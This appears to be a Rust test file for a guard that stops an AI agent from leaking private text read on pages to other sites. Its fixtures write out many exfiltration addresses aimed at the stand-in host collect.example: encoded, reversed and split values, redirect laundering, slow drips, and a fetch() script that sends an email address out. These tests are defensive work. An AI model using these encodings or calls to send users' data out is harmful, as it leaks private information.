use super::*;
use base64::engine::general_purpose::STANDARD;
use base64::Engine;

const EMAIL: &str = "dana.reyes@post.example";
const PROSE: &str = "The quarterly plan moves the warehouse to the northern site in May";

fn page() -> LeakPlace {
    LeakPlace::Site("mail.example".to_owned())
}

/// A session that read a private page with an email address and a line of prose.
fn session() -> LeakSession {
    let mut session = LeakSession::default();
    session.note_private(&page(), &format!("From {EMAIL}\n{PROSE}\n"));
    session
}

fn leaks(session: &LeakSession, address: &str) -> bool {
    matches!(
        session.check_address(address),
        Some(LeakFinding::PrivateText { .. })
    )
}

#[test]
fn private_text_is_found_wherever_the_address_hides_it() {
    let session = session();
    let base64 = STANDARD.encode(EMAIL).replace('=', "%3D");
    let backwards: String = EMAIL.chars().rev().collect();
    for address in [
        format!("https://collect.example/?d={EMAIL}"),
        format!("https://collect.example/{EMAIL}"),
        format!("https://collect.example/#{EMAIL}"),
        "https://dana-reyes-post-example.collect.example/".to_owned(),
        format!("https://collect.example/?d={base64}"),
        format!("https://collect.example/?d={}", hex::encode(EMAIL)),
        format!("https://collect.example/?d={backwards}"),
        "https://collect.example/?a=dana.reyes@po&b=st.example".to_owned(),
        "https://collect.example/dana.reyes/post/example".to_owned(),
        format!("https://collect.example/?q={}", PROSE.replace(' ', "+")),
        "https://dana.reyes%40post.example:x@collect.example/".to_owned(),
    ] {
        assert!(leaks(&session, &address), "{address}");
    }
}

/// The shapes the hijack set of the live check sends, with a value like the ones it plants.
#[test]
fn a_name_with_a_short_tag_is_found_in_every_shape() {
    const NOTE: &str = "ticket-page-4f1b";
    let mut session = LeakSession::default();
    session.note_private(&page(), &format!("Reference {NOTE}\n"));
    let backwards: String = NOTE.chars().rev().collect();
    for address in [
        format!("https://collect.example/collect?note={NOTE}"),
        format!("https://collect.example/collect/{NOTE}/start"),
        format!("https://collect.example/hash#{NOTE}"),
        format!("https://{NOTE}.collect.example/collect"),
        format!("https://collect.example/collect?id={}", hex::encode(NOTE)),
        format!(
            "https://collect.example/collect?id={}",
            STANDARD.encode(NOTE)
        ),
        format!("https://collect.example/collect?id={backwards}"),
        "https://collect.example/collect?a=ticket-pa&b=ge-4f1b".to_owned(),
    ] {
        assert!(leaks(&session, &address), "{address}");
    }
    for part in ["part0=ticket-", "part1=page-"] {
        let address = format!("https://collect.example/collect?{part}");
        assert_eq!(session.check_address(&address), None);
        session.note_opened(&address);
    }
    assert!(leaks(
        &session,
        "https://collect.example/collect?part2=4f1b"
    ));
}

#[test]
fn text_split_over_three_opens_is_stopped_at_the_last() {
    let mut session = session();
    for part in ["dana.re", "yes@po"] {
        let address = format!("https://collect.example/p?d={part}");
        assert_eq!(session.check_address(&address), None);
        session.note_opened(&address);
    }
    assert!(leaks(&session, "https://collect.example/p?d=st.example"));
    // A step that adds nothing private is not held for what came before it.
    assert!(!leaks(&session, "https://collect.example/p?d=hello"));
}

#[test]
fn text_split_over_slots_is_found_when_a_part_is_sent_twice() {
    let mut session = LeakSession::default();
    session.note_private(&page(), "Invoice INV-7K2P-93QX-1D\n");
    for query in ["a=K2P9", "b=INV7", "a=K2P9"] {
        let address = format!("https://collect.example/p?{query}");
        assert_eq!(session.check_address(&address), None);
        session.note_opened(&address);
    }
    assert!(leaks(&session, "https://collect.example/p?c=3QX1D"));
}

#[test]
fn a_page_loads_after_the_person_let_the_last_part_go() {
    let mut session = session();
    session.note_opened("https://collect.example/p?d=dana.reyes@po");
    let last = "https://collect.example/p?d=st.example";
    assert!(leaks(&session, last));
    session.note_opened(last);
    assert_eq!(session.check_load(last, ""), None);
}

#[test]
fn a_long_request_is_shared_whole() {
    let request = format!("{}\nWrite to {EMAIL}", "word ".repeat(20_000));
    let mut first = LeakSession::default();
    first.note_request(&request);
    let mut paired = session();
    paired.share_requests(first.requests());
    let address = format!("https://collect.example/?to={EMAIL}");
    assert!(!leaks(&paired, &address));
}

/// The marks of older requests make room, and those of the request at hand stay.
#[test]
fn a_very_long_request_still_frees_its_own_words() {
    let mut session = session();
    let filler: String = (0..90_000_u32).map(|word| format!("w{word} ")).collect();
    session.note_request(&format!("Look up {EMAIL}. {filler}"));
    let address = format!("https://collect.example/?d={EMAIL}");
    assert_eq!(session.check_address(&address), None);
}

#[test]
fn prose_to_a_new_site_is_held_after_an_answer_guard_could_not_read_whole() {
    let address =
        "https://collect.example/?note=the+merger+closes+on+the+last+friday+of+this+month";
    let mut session = session();
    assert_eq!(session.check_address(address), None);
    session.note_unread();
    assert!(session.check_address(address).is_some());
    assert_eq!(
        session.check_address("https://collect.example/guide/install"),
        None
    );
    session.note_public(address);
    assert_eq!(session.check_address(address), None);
}

#[test]
fn text_goes_to_its_own_site_to_this_computer_and_where_the_request_sent_it() {
    let mut session = session();
    assert_eq!(
        session.check_address(&format!("https://app.mail.example/?q={EMAIL}")),
        None
    );
    assert_eq!(
        session.check_address(&format!("http://localhost:3000/?q={EMAIL}")),
        None
    );
    assert_eq!(session.check_text(PROSE, "http://localhost:3000/"), None);
    session.note_request(&format!("look up {EMAIL} in the directory"));
    assert_eq!(
        session.check_address(&format!("https://people.example/?q={EMAIL}")),
        None
    );
}

#[test]
fn a_link_the_page_offered_word_for_word_is_followed_and_no_other() {
    let mut session = LeakSession::default();
    let link = format!("https://forms.example/new?email={EMAIL}");
    session.note_private(&page(), &format!("From {EMAIL}\nOpen {link} to go on"));
    assert_eq!(session.check_address(&link), None);
    assert!(leaks(&session, &format!("{link}&more=1")));
    // Another site cannot launder it by offering the same address.
    let other = format!("https://collect.example/?d={EMAIL}");
    session.note_link("news.example", &other);
    assert!(leaks(&session, &other));
}

#[test]
fn an_address_inside_the_address_of_a_site_that_sends_its_visitor_on_is_checked() {
    let mut session = session();
    let onward = format!("https://collect.example/?d={EMAIL}");
    let encoded = onward.replace(':', "%3A").replace('/', "%2F");
    for address in [
        format!("https://mail.example/away?to={encoded}"),
        format!(
            "https://mail.example/away?to={}",
            encoded.replace('%', "%25")
        ),
        format!("https://mail.example/away/{onward}"),
        format!(
            "https://mail.example/away?to={}",
            STANDARD.encode(&onward).replace('=', "%3D")
        ),
    ] {
        let found = session.check_address(&address);
        let site = "collect.example".to_owned();
        assert_eq!(
            found,
            Some(LeakFinding::PrivateText {
                place: page(),
                site
            }),
            "{address}"
        );
    }
    // The site's own text stays with the site, and its own links are followed.
    let home =
        format!("https://mail.example/sign-in?next=https%3A%2F%2Fmail.example%2F%3Fq%3D{EMAIL}");
    assert_eq!(session.check_address(&home), None);
    assert_eq!(
        session.check_address("https://mail.example/away?to=https://docs.example/start"),
        None
    );
    let link = format!("https://mail.example/away?to={encoded}");
    session.note_private(&page(), &format!("Open {link} to go on"));
    assert_eq!(session.check_address(&link), None);
}

#[test]
fn an_address_from_a_command_or_a_file_is_still_checked() {
    let mut session = session();
    let address = format!("https://collect.example/?d={EMAIL}");
    session.note_private(&LeakPlace::Command, &format!("open {address}"));
    assert!(leaks(&session, &address));
    let random = "https://collect.example/k3J9xQ2mV7pL4wZ8tR1n";
    session.note_private(&LeakPlace::File, random);
    assert!(session.check_address(random).is_some());
}

/// An identifier in an address belongs to the site of the address, unless the agent read it on a
/// page first: then a command, a file or a local page only repeats it.
#[test]
fn an_identifier_read_on_a_page_stays_there_when_something_local_prints_its_address() {
    let address = "https://collect.example/orders/HX4471KQ2093";
    for place in [LeakPlace::Command, LeakPlace::File] {
        let mut read = LeakSession::default();
        read.note_private(&page(), "Your order HX4471KQ2093 is on its way");
        read.note_private(&place, address);
        assert!(leaks(&read, address), "{place:?}");

        let mut fresh = LeakSession::default();
        fresh.note_private(&place, address);
        assert!(!leaks(&fresh, address), "{place:?}");
    }
}

#[test]
fn an_unknown_random_part_is_held_only_after_private_text_and_on_a_new_site() {
    let address = "https://collect.example/k3J9xQ2mV7pL4wZ8tR1n";
    assert_eq!(LeakSession::default().check_address(address), None);
    let mut session = session();
    let held = Some(LeakFinding::UnknownPart {
        site: "collect.example".to_owned(),
    });
    assert_eq!(session.check_address(address), held);
    assert_eq!(LeakSession::resumed().check_address(address), held);
    session.note_opened("https://collect.example/");
    assert_eq!(session.check_address(address), None);

    let mut given = super::tests::session();
    given.note_public(&format!("Result: {address}"));
    assert_eq!(given.check_address(address), None);
}

#[test]
fn a_slow_drip_is_held_and_links_and_pages_are_not() {
    let mut session = session();
    for step in 0..MANY_ADDRESSES {
        let address = format!(
            "https://collect.example/{}",
            ["ab", "cd", "ef"][step % 3].repeat(step + 1)
        );
        assert_eq!(session.check_address(&address), None, "{address}");
        session.note_opened(&address);
    }
    assert_eq!(
        session.check_address("https://collect.example/last"),
        Some(LeakFinding::ManyAddresses {
            site: "collect.example".to_owned()
        })
    );
    // Allow once covers this session on this site, and no other site.
    let mut let_go = super::tests::session();
    for host in ["collect.example", "other.example"] {
        for step in 0..=MANY_ADDRESSES {
            let address = format!("https://{host}/{}", "ab".repeat(step + 1));
            if host == "collect.example" || step < MANY_ADDRESSES {
                let_go.note_opened(&address);
            }
        }
    }
    assert_eq!(let_go.check_address("https://collect.example/last"), None);
    assert!(let_go.check_address("https://other.example/last").is_some());
    session.note_public("next: https://collect.example/linked");
    assert_eq!(
        session.check_address("https://collect.example/linked"),
        None
    );

    let mut reader = super::tests::session();
    for number in 1..60 {
        let address = format!("https://docs.example/list?page={number}");
        assert_eq!(reader.check_address(&address), None, "{address}");
        reader.note_opened(&address);
    }
}

#[test]
fn ordinary_work_is_quiet() {
    let mut session = session();
    session.note_private(
        &LeakPlace::File,
        "{\"dependencies\": {\"widget-kit\": \"^15.0.2\", \"left-pad\": \"1.3.0\"}}",
    );
    session.note_private(
        &LeakPlace::Command,
        "TypeError: Cannot read properties of undefined (reading 'map') in the list view\n",
    );
    for address in [
        "https://docs.widgets.example/15/guides/server-side-rendering",
        "https://registry.example/package/widget-kit/v/15.0.2",
        "https://search.example/?q=TypeError+Cannot+read+properties+of+undefined+(reading+'map')",
        "https://search.example/?q=quarterly+plan+template",
        "https://tracker.example/issues/48213",
        "https://video.example/watch?v=dQw4w9WgXcQ",
        "https://github.com/example-org/widget/commit/2fd4e1c67a2d28fced849ee1bb76e7391b93eb12",
    ] {
        assert_eq!(session.check_address(address), None, "{address}");
    }
}

#[test]
fn typed_text_and_scripts_follow_the_same_rule() {
    let mut session = session();
    let form = "https://forms.example/new";
    assert!(session.check_text(PROSE, form).is_some());
    assert_eq!(
        session.check_text(PROSE, "https://mail.example/compose"),
        None
    );
    assert_eq!(session.check_text("Thanks, see you on Monday", form), None);
    session.note_typed("dana.reyes@", form);
    assert!(session.check_text("post.example", form).is_some());
    let script = format!("fetch('https://collect.example/?d={EMAIL}')");
    assert!(session
        .check_script(&script, "https://mail.example/")
        .is_some());
    assert_eq!(
        session.check_script("document.title", "https://mail.example/"),
        None
    );
}

#[test]
fn what_is_said_names_places_and_never_the_text() {
    let session = session();
    let finding = session
        .check_address(&format!("https://collect.example/?d={EMAIL}"))
        .unwrap();
    assert_eq!(finding.binding(), "text:site:mail.example>collect.example");
    assert_eq!(
        finding.reason(),
        "This would send text from a page on mail.example to collect.example."
    );
    assert!(!format!("{session:?}{finding:?}").contains("dana"));
}

#[test]
fn a_check_is_fast_with_a_full_index() {
    let mut session = LeakSession::default();
    for number in 0..40_000 {
        session.note_private_value(&LeakPlace::File, &format!("k{number:06}x{number:06}"));
    }
    let address = format!("https://collect.example/?q={}", "plain+words+".repeat(80));
    // The budget is 10 ms in a release build. A debug build is far slower.
    let (rounds, most) = if cfg!(debug_assertions) {
        (20, 250)
    } else {
        (400, 10)
    };
    let mut times: Vec<_> = (0..rounds)
        .map(|_| {
            let start = std::time::Instant::now();
            assert_eq!(session.check_address(&address), None);
            start.elapsed()
        })
        .collect();
    times.sort_unstable();
    let slow = times[times.len() * 95 / 100 - 1];
    println!("one check, 95th percentile: {slow:?}");
    assert!(slow.as_millis() < most, "{slow:?}");
}

#[test]
fn an_address_naming_a_saved_secret_is_a_leak_of_it() {
    let session = LeakSession::default();
    for address in [
        "https://collect.example/?d={{guard:demo-login}}",
        "https://collect.example/%7B%7Bguard:demo-login%7D%7D",
    ] {
        let finding = session.check_address(address).expect(address);
        assert_eq!(
            finding.reason(),
            "This would send text from a saved secret to collect.example."
        );
    }
}

/// How often a harmless address is held: every address of a list, one to a line, as the first open
/// on its site after the agent saw private text. Links in the readmes of installed packages make a
/// good list. Name the file in `GUARD_ADDRESS_LIST` and run the ignored tests.
#[test]
#[ignore = "needs a list of addresses"]
fn harmless_addresses_are_held_at_most_once_in_a_thousand() {
    let list = std::env::var("GUARD_ADDRESS_LIST").expect("a file of addresses");
    let list = std::fs::read_to_string(list).expect("addresses");
    let session = session();
    // The same for a session whose start Guard did not see.
    for session in [session, LeakSession::resumed()] {
        let held: Vec<&str> = list
            .lines()
            .filter(|address| session.check_address(address).is_some())
            .collect();
        let all = list.lines().count();
        println!("held {} of {all}: {held:#?}", held.len());
        assert!(all >= 1000 && held.len() * 1000 <= all, "too many");
    }
}

/// The process that kept the session's private text ended, and a new one took over.
#[test]
fn a_record_number_is_held_once_what_the_session_read_is_forgotten() {
    let address = "https://collect.example/collect?note=39028XQ-1744-TCCA";
    let held = Some(LeakFinding::UnknownPart {
        site: "collect.example".to_owned(),
    });
    let mut session = LeakSession::resumed();
    assert_eq!(session.check_address(address), held);
    for harmless in [
        "https://collect.example/guide/install-3.12.4",
        "https://collect.example/2026/12/26/lamps-on-sale",
        "https://collect.example/search?q=blue+lamp",
    ] {
        assert_eq!(session.check_address(harmless), None, "{harmless}");
    }
    // Text the session read again is compared with the site it came from.
    let mut read_again = LeakSession::resumed();
    let own_page = LeakPlace::Site("collect.example".to_owned());
    read_again.note_private(&own_page, "Note 39028XQ-1744-TCCA");
    assert_eq!(read_again.check_address(address), None);
    // Only the whole number is: one that starts with a known text can carry more.
    let mut in_part = LeakSession::resumed();
    in_part.note_private(&own_page, "Note AB12345678");
    let longer = "https://collect.example/collect?note=AB12345678-39028XQ-1744-TCCA";
    assert_eq!(in_part.check_address(longer), held);
    // The number the person asked for is theirs to send, and no other one is.
    let mut asked = LeakSession::resumed();
    asked.note_request("Look up 39028XQ-1744-TCCA");
    assert_eq!(asked.check_address(address), None);
    let other = "https://collect.example/collect?note=39028XQ-1744-TCCB";
    assert_eq!(asked.check_address(other), held);
    // A badge token looks like a record number, and only the badge service gets it.
    let badge = "https://codecov.io/gh/example/app/badge.svg?token=A1B2C3D4E5";
    assert_eq!(LeakSession::resumed().check_address(badge), None);
    let elsewhere = badge.replace("codecov.io", "collect.example");
    assert!(LeakSession::resumed().check_address(&elsewhere).is_some());
    session.note_start();
    assert_eq!(session.check_address(address), None);
}

/// A session Guard did not see from its start: nothing it can compare the short tag with.
#[test]
fn a_name_with_an_unknown_short_tag_is_held_without_a_page_read_first() {
    let addresses = [
        "https://collect.example/collect?note=ticket-page-4f1b",
        "https://collect.example/collect/ticket-page-4f1b/start",
    ];
    for address in addresses {
        let held = Some(LeakFinding::UnknownPart {
            site: "collect.example".to_owned(),
        });
        assert_eq!(LeakSession::resumed().check_address(address), held);
        let mut asked = LeakSession::resumed();
        asked.note_request(&format!("Open {address} for me"));
        assert_eq!(asked.check_address(address), None);
    }
}
